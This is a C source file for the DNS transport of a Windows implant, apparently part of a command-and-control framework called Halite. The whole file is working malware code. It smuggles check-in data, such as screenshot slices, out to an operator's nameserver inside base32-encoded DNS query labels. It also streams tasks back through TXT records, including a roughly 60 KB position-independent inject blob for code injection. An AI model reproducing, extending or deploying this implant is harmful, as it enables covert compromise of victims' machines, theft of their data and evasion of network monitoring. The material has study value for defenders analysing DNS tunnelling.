#include <winsock2.h> /* must precede windows.h (pulled in via implant.h) */
#include <ws2tcpip.h>

#include "dns.h"
#include "pic_api.h"
#include "pic_alloc.h"
#include "transport.h"
#include "util.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * DNS beacon transport (docs/protocol.md "Transports").
 *
 * One check-in is one DNS *exchange* against the nameserver baked into the
 * payload (cfg->host : cfg->port, typically 53):
 *
 *   query name:  <sid>.<seq>.<data labels>.<domain>
 *
 *   sid   4 hex chars, random per exchange (the server keys reassembly
 *         sessions by (client ip, sid))
 *   seq   decimal chunk index; "f<seq>" selects a RESPONSE chunk
 *   data  up to DNS_LABELS_PER_QUERY base32 labels of <= DNS_LABEL_MAX
 *         chars (RFC 4648 lowercase, no padding). A query whose data is
 *         short of a full chunk (or empty) is the END marker.
 *
 * The request body is base32-encoded as one char stream and split into
 * <= 189-char chunks; the server reassembles, runs the check-in, and
 * chunks its wire response the same way. Every query is answered with a
 * TXT record: empty while the request is incomplete (doubles as the ACK),
 * then response chunks — the query that completes the request carries
 * response chunk 0 in the same reply (fast path), later chunks are fetched
 * with "f<seq>" queries until a short/empty chunk ends the response.
 *
 * Queries are sent lock-step (one at a time, ~DNS_PACING_MS apart, 2s
 * timeout, DNS_SEND_RETRIES retries); any failure fails the exchange and
 * the beacon loop retries the whole check-in after its 5s backoff.
 */

/* ---- wire limits (must match server/src/dns.cr) ---- */
#define DNS_LABEL_MAX        63                        /* per label, chars */
#define DNS_LABELS_PER_QUERY 3                         /* per query, labels */
#define DNS_CHUNK_MAX        (DNS_LABEL_MAX * DNS_LABELS_PER_QUERY) /* 189 */
#define DNS_MAX_REQUEST      8192   /* raw request body bytes, one exchange */
/* Raw response body cap for one exchange. Sized so the largest dispatched
 * task fits a SINGLE exchange: an inject task carries the whole PIC blob
 * (~60 KB) as one raw TK_DATA record. The fetch phase streams any size in
 * DNS_CHUNK_MAX chunks anyway - the cap only bounds what one exchange may
 * accumulate (memory + query count). Keep in sync with server/src/dns.cr. */
#define DNS_MAX_RESPONSE     (128 * 1024)
#define DNS_QUERY_TIMEOUT_MS 2000
#define DNS_SEND_RETRIES     2      /* retries after the first attempt */
/* Queries are lock-step anyway (each waits for its own ACK reply), so the
 * pacing is only burst courtesy; big upload slices ride in one beacon. */
#define DNS_PACING_MS        25
/* The fetch phase pulls response chunks from the server's in-memory
 * session, so pacing there can be much tighter - or a ~520-chunk inject
 * delivery would spend most of its time sleeping. */
#define DNS_FETCH_PACING_MS  5

/* Char-stream capacity for a raw cap: ceil(cap*8/5) chars + slack. */
#define DNS_STREAM_CAP(raw) (((raw) * 8 / 5) + 16)

static const char B32_ALPHABET[] = "abcdefghijklmnopqrstuvwxyz234567";

/* ---- base32 codec (RFC 4648, lowercase, unpadded) ---- */

/* Encodes len bytes; dst needs DNS_STREAM_CAP(len) bytes. Returns char
 * count (NUL-terminates dst). */
static size_t b32_encode(const unsigned char *src, size_t len, char *dst)
{
    size_t o = 0;
    unsigned int bitbuf = 0;
    int bitcount = 0;
    for (size_t i = 0; i < len; i++) {
        bitbuf = (bitbuf << 8) | src[i];
        bitcount += 8;
        while (bitcount >= 5) {
            dst[o++] = B32_ALPHABET[(bitbuf >> (bitcount - 5)) & 0x1F];
            bitcount -= 5;
        }
    }
    if (bitcount > 0) {
        dst[o++] = B32_ALPHABET[(bitbuf << (5 - bitcount)) & 0x1F];
    }
    dst[o] = '\0';
    return o;
}

static int b32_val(char c)
{
    if (c >= 'a' && c <= 'z') {
        return c - 'a';
    }
    if (c >= 'A' && c <= 'Z') {
        return c - 'A';
    }
    if (c >= '2' && c <= '7') {
        return c - '2' + 26;
    }
    return 0; /* be lenient on the wire: unknown chars decode as 'a' */
}

/* Decodes chars base32 chars; returns a malloc'd buffer (NUL-terminated),
 * sets *out_len. The trailing partial 5-bit group is zero-padded/dropped,
 * so chunk boundaries may fall mid-group. NULL on allocation failure. */
static unsigned char *b32_decode(const char *src, size_t chars, size_t *out_len)
{
    unsigned char *out = xmalloc(chars + 1); /* chars*5 bits -> < chars bytes */
    if (!out) {
        return NULL;
    }
    size_t o = 0;
    unsigned int bitbuf = 0;
    int bitcount = 0;
    for (size_t i = 0; i < chars; i++) {
        bitbuf = (bitbuf << 5) | (unsigned)b32_val(src[i]);
        bitcount += 5;
        if (bitcount >= 8) {
            out[o++] = (unsigned char)((bitbuf >> (bitcount - 8)) & 0xFF);
            bitcount -= 8;
        }
    }
    out[o] = '\0';
    *out_len = o;
    return out;
}

/* ---- DNS wire format ---- */

/* Appends one length-prefixed label. -1 when it does not fit. */
static int qname_label(unsigned char *buf, size_t cap, size_t *pos,
                       const char *label, size_t len)
{
    if (len > 63 || *pos + 1 + len > cap) {
        return -1;
    }
    buf[(*pos)++] = (unsigned char)len;
    memcpy(buf + *pos, label, len);
    *pos += len;
    return 0;
}

/*
 * Builds a query datagram: <sid>.<seq>[.<data labels>].<domain>, QTYPE=TXT.
 * data is data_len chars (a chunk slice of the stream, <= DNS_CHUNK_MAX) or
 * NULL/0 (fetch / end-marker query); it is split into <= DNS_LABEL_MAX-char
 * labels. data_len is passed explicitly — the stream buffer is not
 * NUL-terminated at the chunk boundary. tid identifies the exchange.
 */
static int build_query(const char *sid, const char *seq_label,
                       const char *data, size_t data_len, const char *domain,
                       unsigned short tid, unsigned char *out, size_t cap,
                       size_t *out_len)
{
    if (cap < 16) {
        return -1;
    }
    memset(out, 0, 12);
    out[0] = (unsigned char)(tid >> 8);
    out[1] = (unsigned char)(tid & 0xFF);
    out[2] = 0x01; /* flags: RD=1 */
    out[3] = 0x00;
    out[4] = 0x00; /* QDCOUNT=1 */
    out[5] = 0x01;

    size_t pos = 12;
    if (qname_label(out, cap, &pos, sid, strlen(sid)) != 0) {
        return -1;
    }
    if (qname_label(out, cap, &pos, seq_label, strlen(seq_label)) != 0) {
        return -1;
    }
    if (data && data_len > 0) {
        size_t left = data_len;
        size_t off = 0;
        while (left > 0) {
            size_t take = left > DNS_LABEL_MAX ? DNS_LABEL_MAX : left;
            if (qname_label(out, cap, &pos, data + off, take) != 0) {
                return -1;
            }
            off += take;
            left -= take;
        }
    }
    /* Zone domain, label by label. */
    const char *p = domain;
    while (*p) {
        const char *dot = strchr(p, '.');
        size_t len = dot ? (size_t)(dot - p) : strlen(p);
        if (len > 0 && qname_label(out, cap, &pos, p, len) != 0) {
            return -1;
        }
        p = dot ? dot + 1 : p + len;
    }
    out[pos++] = 0x00; /* root label */
    out[pos++] = 0x00; /* QTYPE=TXT */
    out[pos++] = 0x10;
    out[pos++] = 0x00; /* QCLASS=IN */
    out[pos++] = 0x01;
    *out_len = pos;
    return 0;
}

/* Skips a DNS name (labels and/or a compression pointer) at *pos.
 * Returns the new position, (size_t)-1 on overrun. */
static size_t skip_name(const unsigned char *msg, size_t len, size_t pos)
{
    for (;;) {
        if (pos >= len) {
            return (size_t)-1;
        }
        unsigned char l = msg[pos];
        if (l == 0) {
            return pos + 1;
        }
        if ((l & 0xC0) == 0xC0) {
            return pos + 2; /* compression pointer */
        }
        pos += 1 + l;
    }
}

/*
 * Extracts the first TXT answer's character string from a response
 * datagram into out (NUL-terminated, truncated to cap-1). Returns the
 * char count, 0 for an empty TXT (ACK / end marker), -1 when the
 * datagram is not a matching response.
 */
static int parse_response_txt(const unsigned char *msg, size_t len,
                              unsigned short tid, char *out, size_t cap)
{
    if (len < 12) {
        return -1;
    }
    if ((msg[2] & 0x80) == 0) {
        return -1; /* not a response */
    }
    if (msg[0] != (unsigned char)(tid >> 8) ||
        msg[1] != (unsigned char)(tid & 0xFF)) {
        return -1; /* stale / foreign datagram */
    }
    unsigned qd = ((unsigned)msg[4] << 8) | msg[5];
    unsigned an = ((unsigned)msg[6] << 8) | msg[7];
    if (qd != 1 || an < 1) {
        return -1;
    }

    size_t pos = skip_name(msg, len, 12); /* question qname */
    if (pos == (size_t)-1) {
        return -1;
    }
    pos += 4; /* QTYPE + QCLASS */
    if (pos + 10 > len) {
        return -1;
    }
    pos = skip_name(msg, len, pos); /* answer name (pointer) */
    if (pos == (size_t)-1) {
        return -1;
    }
    pos += 4;  /* TYPE + CLASS */
    pos += 4;  /* TTL */
    if (pos + 2 > len) {
        return -1;
    }
    unsigned rdlen = ((unsigned)msg[pos] << 8) | msg[pos + 1];
    pos += 2;
    if (pos + rdlen > len) {
        return -1;
    }

    /* RDATA is a single character-string: [len][chars...]. */
    if (rdlen == 0) {
        out[0] = '\0';
        return 0;
    }
    size_t slen = msg[pos]; /* string length byte */
    if ((size_t)slen + 1 > rdlen) {
        slen = rdlen - 1;
    }
    if (slen >= cap) {
        slen = cap - 1;
    }
    memcpy(out, msg + pos + 1, slen);
    out[slen] = '\0';
    return (int)slen;
}

/* ---- exchange ---- */

/*
 * Sends one query datagram and waits for the matching reply, retrying up
 * to DNS_SEND_RETRIES times (SO_RCVTIMEO bounds each attempt). Appends the
 * reply's TXT chars to chars_out; returns the appended count, 0 for an
 * empty reply (ACK / end marker), -1 when the retries ran out or the
 * socket failed.
 */
static int dns_send_query(SOCKET s, const struct sockaddr_in *srv,
                          unsigned short tid, const unsigned char *q,
                          size_t qlen, strbuf *chars_out)
{
    char reply[768];
    for (int attempt = 0; attempt <= DNS_SEND_RETRIES; attempt++) {
        if (api.sendto(s, (const char *)q, (int)qlen, 0,
                   (const struct sockaddr *)srv, sizeof(*srv)) == SOCKET_ERROR) {
            debug_log("dns: sendto failed (err=%d)", api.WSAGetLastError());
            return -1;
        }
        debug_log("dns: query sent (attempt %d, %d bytes)", attempt + 1,
                  (int)qlen);
        for (;;) {
            struct sockaddr_in from;
            int flen = sizeof(from);
            int n = api.recvfrom(s, reply, (int)sizeof(reply), 0,
                             (struct sockaddr *)&from, &flen);
            if (n < 0) {
                int err = api.WSAGetLastError();
                if (err == WSAETIMEDOUT) {
                    debug_log("dns: no reply within %dms, retrying",
                              DNS_QUERY_TIMEOUT_MS);
                    break; /* no reply in time: retry the query */
                }
                if (err == WSAECONNRESET) {
                    continue; /* stray ICMP port-unreachable: keep waiting */
                }
                debug_log("dns: recvfrom failed (err=%d)", err);
                return -1;
            }
            if (n <= 0) {
                continue;
            }
            char txt[DNS_CHUNK_MAX + 1];
            txt[0] = '\0';
            int got = parse_response_txt((const unsigned char *)reply,
                                         (size_t)n, tid, txt, sizeof(txt));
            if (got < 0) {
                debug_log("dns: ignoring foreign datagram (%d bytes, tid "
                          "mismatch or bad format)",
                          n);
                continue; /* not our exchange: keep waiting until timeout */
            }
            if (got == 0) {
                debug_log("dns: reply parsed: empty TXT (ACK / end marker)");
                return 0; /* empty TXT: ACK (request phase) / end (fetch) */
            }
            debug_log("dns: reply parsed: %d TXT chars", got);
            if (sb_append(chars_out, txt, (size_t)got) != 0) {
                debug_log("dns: out of memory appending reply");
                return -1;
            }
            return got;
        }
    }
    debug_log("dns: retries exhausted (%d attempts)", DNS_SEND_RETRIES + 1);
    return -1;
}

/* ---- transfer progress reporting ----
 *
 * A large exchange streams in DNS_CHUNK_MAX-char packets: the request phase
 * uploads the check-in body (a screenshot slice, say) and the fetch phase
 * pulls the response (an inject blob, ~500 packets for the default payload).
 * Both log a throttled "k/N packets (x%)" line so the operator sees a
 * multi-second transfer advancing instead of a silent console. */

/* Phases under this many packets are routine check-ins; they stay quiet. */
#define DNS_PROGRESS_MIN 3

/* True when a progress line should be emitted for packet `done` of `total`:
 * ~20 checkpoints across the transfer plus the final packet. A 5000-packet
 * upload therefore prints ~21 lines, not 5000. */
static int dns_progress_due(size_t done, size_t total)
{
    if (total < DNS_PROGRESS_MIN) {
        return 0;
    }
    size_t step = total / 20; /* ~20 checkpoints; >= 1 whenever total >= 1 */
    if (step < 1) {
        step = 1;
    }
    return (done % step == 0) || (done == total);
}

/*
 * Derives the expected total base32 char count of the response from the
 * chars accumulated so far. Chunk 0 carries the 9-byte Halite frame header
 * (wire.h), whose u32 at offset 5 declares the body length - so the whole
 * frame is WIRE_HEADER_LEN + body_len bytes and base32-encodes to a known
 * char count. That lets the fetch phase report real "k/N packets" progress
 * even though the server decides the response length. Returns 0 while fewer
 * than 15 chars have arrived (too few to decode the header) or the prefix
 * does not look like a frame; callers treat that as "total unknown".
 */
static size_t dns_response_total_chars(const strbuf *resp_stream)
{
    /* A 9-byte header is 72 bits; base32 carries 5 bits per char, so 15
     * chars is the minimum that decodes all of it. */
    if (!resp_stream->data || resp_stream->len < 15) {
        return 0;
    }
    size_t n = resp_stream->len < DNS_CHUNK_MAX ? resp_stream->len
                                                : DNS_CHUNK_MAX;
    size_t out_len = 0;
    unsigned char *dec = b32_decode(resp_stream->data, n, &out_len);
    if (!dec || out_len < WIRE_HEADER_LEN) {
        xfree(dec);
        return 0;
    }
    size_t total = 0;
    if (dec[0] == WIRE_MAGIC_0 && dec[1] == WIRE_MAGIC_1 &&
        dec[2] == WIRE_MAGIC_2 && dec[3] == 1) {
        uint32_t body_len = (uint32_t)dec[5] | ((uint32_t)dec[6] << 8) |
                            ((uint32_t)dec[7] << 16) |
                            ((uint32_t)dec[8] << 24);
        size_t frame_len = WIRE_HEADER_LEN + (size_t)body_len;
        /* Char count b32_encode would produce for frame_len bytes: 8 chars
         * per 5-byte group, plus one for a trailing partial group. */
        total = (frame_len * 8) / 5 + (((frame_len * 8) % 5) ? 1 : 0);
    }
    xfree(dec);
    return total;
}

static int dns_post(const implant_config *cfg, const void *body,
                    size_t body_len, const char *agent_key,
                    transport_response *resp)
{
    /* Winsock is up: the beacon loop called the vtable's init() once - but
     * a failed init is not fatal, so re-check the slots before use. */
    if (!net_ws_ok()) {
        debug_log("dns: ws2_32 slots unresolved");
        return -1;
    }
    if (cfg->dns_domain[0] == '\0') {
        debug_log("dns: payload built without a DNS domain");
        return -1; /* DNS payload built without a domain: misconfigured */
    }
    /* The agent key rides inside the body as a WIRE_CI_KEY TLV (the DNS
     * transport has no headers); agent_key is HTTP-only. */
    (void)agent_key;

    /* Encode the body into one base32 char stream. */
    char *stream = xmalloc(DNS_STREAM_CAP(body_len));
    if (!stream) {
        debug_log("dns: out of memory encoding check-in body");
        return -1;
    }
    size_t stream_len = b32_encode(body, body_len, stream);
    debug_log("dns: check-in body %lu raw bytes -> %lu base32 chars (%lu "
              "request queries incl. marker)",
              (unsigned long)body_len, (unsigned long)stream_len,
              (unsigned long)(stream_len / DNS_CHUNK_MAX + 1));

    /* One UDP socket per exchange, bound to an ephemeral port: the source
     * stays stable for the whole exchange (the server correlates sessions
     * by (client ip, sid) regardless). */
    SOCKET s = api.socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (s == INVALID_SOCKET) {
        debug_log("dns: socket() failed (err=%d)", api.WSAGetLastError());
        xfree(stream);
        return -1;
    }
    struct sockaddr_in bind_any;
    memset(&bind_any, 0, sizeof(bind_any));
    bind_any.sin_family = AF_INET;
    bind_any.sin_addr.s_addr = INADDR_ANY;
    struct sockaddr_in srv;
    memset(&srv, 0, sizeof(srv));
    srv.sin_family = AF_INET;
    srv.sin_port = api.htons((unsigned short)cfg->port);
    api.inet_pton(AF_INET, cfg->host, &srv.sin_addr);

    DWORD timeout = DNS_QUERY_TIMEOUT_MS;
    api.setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout,
               sizeof(timeout));

    size_t resp_char_cap = DNS_STREAM_CAP(DNS_MAX_RESPONSE);
    strbuf resp_stream;
    sb_init(&resp_stream);

    unsigned short tid = (unsigned short)(rand() & 0xFFFF);
    char sid[5];
    snprintf(sid, sizeof(sid), "%04x", rand() & 0xFFFF);
    debug_log("dns: exchange start -> %s:%d zone %s (sid=%s tid=%04x)",
              cfg->host, cfg->port, cfg->dns_domain, sid, tid);

    int rc = 0; /* flips to -1 on any exchange failure below */
    int fetch_from = 0; /* next RESPONSE chunk index to fetch */
    size_t resp_data_chunks = 0; /* RESPONSE data chunks received so far */
    size_t total_chars = 0;      /* expected response size in chars, read from
                                  * the frame header (0 until decodable) */

    /* ---- phase 1: request chunks, lock-step ----
     * n_queries = full chunks + 1 short/empty end marker (an exactly-full
     * last chunk would leave the server guessing, so a trailing empty
     * query is always sent). */
    size_t n_queries = stream_len / DNS_CHUNK_MAX + 1;

    /* Announce the upload packet total to the server (a "pu<total>" query
     * carrying the agent id in its data label) so it can stream live
     * "k/N packets" progress to operator clients over the event hub. This
     * rides every build, debug or not — the counters are protocol, not
     * debug output. Best effort: a lost announcement only costs the
     * clients their upload progress lines, never the check-in itself. */
    if (n_queries >= DNS_PROGRESS_MIN && cfg->agent_id[0] != '\0') {
        unsigned char q[512];
        size_t qlen = 0;
        char pseq[24];
        snprintf(pseq, sizeof(pseq), "pu%lu", (unsigned long)n_queries);
        if (build_query(sid, pseq, cfg->agent_id, strlen(cfg->agent_id),
                        cfg->dns_domain, tid, q, sizeof(q), &qlen) == 0) {
            strbuf pacc;
            sb_init(&pacc);
            if (dns_send_query(s, &srv, tid, q, qlen, &pacc) < 0) {
                debug_log("dns: upload progress announce lost (best effort)");
            }
            sb_free(&pacc);
        }
    }

    for (size_t i = 0; i < n_queries && rc != -1; i++) {
        size_t off = i * DNS_CHUNK_MAX;
        size_t clen = stream_len > off ? stream_len - off : 0;
        if (clen > DNS_CHUNK_MAX) {
            clen = DNS_CHUNK_MAX;
        }

        unsigned char q[512];
        size_t qlen = 0;
        char seq[16];
        snprintf(seq, sizeof(seq), "%u", (unsigned)i);
        if (build_query(sid, seq, clen ? stream + off : NULL, clen,
                        cfg->dns_domain, tid, q, sizeof(q), &qlen) != 0) {
            debug_log("dns: query %s does not fit the datagram buffer", seq);
            rc = -1;
            break;
        }
        debug_log("dns: request query %s (%lu chars%s)", seq,
                  (unsigned long)clen,
                  clen < DNS_CHUNK_MAX ? ", end marker" : "");
        int got = dns_send_query(s, &srv, tid, q, qlen, &resp_stream);
        if (got < 0) {
            debug_log("dns: request query %s failed", seq);
            rc = -1; /* retries exhausted: fail the exchange */
            break;
        }
        /* Upload progress: n_queries (full chunks + the end marker) is the
         * packet total, known up front. */
        if (dns_progress_due(i + 1, n_queries)) {
            debug_log("dns: upload progress %lu/%lu packets (%lu%%)",
                      (unsigned long)(i + 1), (unsigned long)n_queries,
                      (unsigned long)((i + 1) * 100 / n_queries));
        }
        if (resp_stream.len > resp_char_cap) {
            rc = -1; /* server overran the response cap: abort */
            debug_log("dns: response stream %lu chars exceeds cap %lu, "
                      "aborting exchange",
                      (unsigned long)resp_stream.len,
                      (unsigned long)resp_char_cap);
            break;
        }
        if (i + 1 == n_queries) {
            /* Last request query: a non-empty reply already carried
             * response chunk 0 (fast path), so fetching continues at 1;
             * an empty reply leaves 0 — fetching from there recovers
             * either an empty body or a lost reply. */
            fetch_from = got > 0 ? 1 : 0;
            debug_log("dns: request complete, fetching response from chunk %d",
                      fetch_from);
        }
        api.Sleep(DNS_PACING_MS);
        rc = 0;
    }

    /* ---- phase 2: fetch response chunks until a short/empty one ---- */
    if (rc == 0) {
        if (resp_stream.len > 0) {
            /* The completing request query's reply already carried response
             * chunk 0 (the fast path): count it as the first packet. */
            resp_data_chunks = 1;
        }
        for (int k = fetch_from;; k++) {
            unsigned char q[512];
            size_t qlen = 0;
            char seq[16];
            snprintf(seq, sizeof(seq), "f%d", k);
            if (build_query(sid, seq, NULL, 0, cfg->dns_domain, tid, q,
                            sizeof(q), &qlen) != 0) {
                debug_log("dns: fetch query %s does not fit the datagram buffer",
                          seq);
                rc = -1;
                break;
            }
            debug_log("dns: response fetch %s", seq);
            int got = dns_send_query(s, &srv, tid, q, qlen, &resp_stream);
            if (got < 0) {
                debug_log("dns: response fetch %s failed", seq);
                rc = -1;
                break;
            }
            if (got > 0) {
                resp_data_chunks++;
                /* The frame header (riding chunk 0) declares the total body
                 * length; once it is decodable, report real k/N progress.
                 * total_chars is read once and cached - it cannot change. */
                if (total_chars == 0) {
                    total_chars = dns_response_total_chars(&resp_stream);
                }
                if (total_chars > 0) {
                    size_t total_packets =
                        (total_chars + DNS_CHUNK_MAX - 1) / DNS_CHUNK_MAX;
                    if (dns_progress_due(resp_data_chunks, total_packets)) {
                        debug_log("dns: fetch progress %lu/%lu packets (%lu%%)",
                                  (unsigned long)resp_data_chunks,
                                  (unsigned long)total_packets,
                                  (unsigned long)(resp_data_chunks * 100 /
                                                  total_packets));
                    }
                }
            }
            if (resp_stream.len > resp_char_cap) {
                debug_log("dns: response stream %lu chars exceeds cap %lu, "
                          "aborting exchange",
                          (unsigned long)resp_stream.len,
                          (unsigned long)resp_char_cap);
                rc = -1;
                break;
            }
            if (got < (int)DNS_CHUNK_MAX) {
                debug_log("dns: short chunk (%d chars) ends the response", got);
                break; /* short or empty: end of the response */
            }
            api.Sleep(DNS_FETCH_PACING_MS);
        }
    }

    if (rc == 0) {
        size_t out_len = 0;
        unsigned char *decoded =
            b32_decode(resp_stream.data ? resp_stream.data : "",
                       resp_stream.len, &out_len);
        if (!decoded) {
            debug_log("dns: out of memory decoding response");
            rc = -1;
        } else {
            debug_log("dns: response %lu chars -> %lu raw bytes",
                      (unsigned long)resp_stream.len, (unsigned long)out_len);
            char *body_out = xmalloc(out_len + 1);
            if (!body_out) {
                debug_log("dns: out of memory copying response body");
                xfree(decoded);
                rc = -1;
            } else {
                memcpy(body_out, decoded, out_len);
                body_out[out_len] = '\0';
                resp->status = 200;
                resp->body = body_out;
                resp->body_len = out_len;
                xfree(decoded);
            }
        }
    } else {
        debug_log("dns: exchange failed (rc=%d)", rc);
    }

    sb_free(&resp_stream);
    xfree(stream);
    api.closesocket(s);
    return rc;
}

static void dns_free_response(transport_response *resp)
{
    if (resp) {
        xfree(resp->body);
        resp->body = NULL;
        resp->body_len = 0;
        resp->status = 0;
    }
}

/* The DNS request cap: build_checkin_body clips queued results to fit one
 * exchange (docs/protocol.md). */
static size_t dns_request_limit(void)
{
    return DNS_MAX_REQUEST;
}

const implant_transport transport_dns = {
    .name            = "dns",
    .init            = net_wsa_init,
    .post            = dns_post,
    .free_response   = dns_free_response,
    .request_limit   = dns_request_limit,
};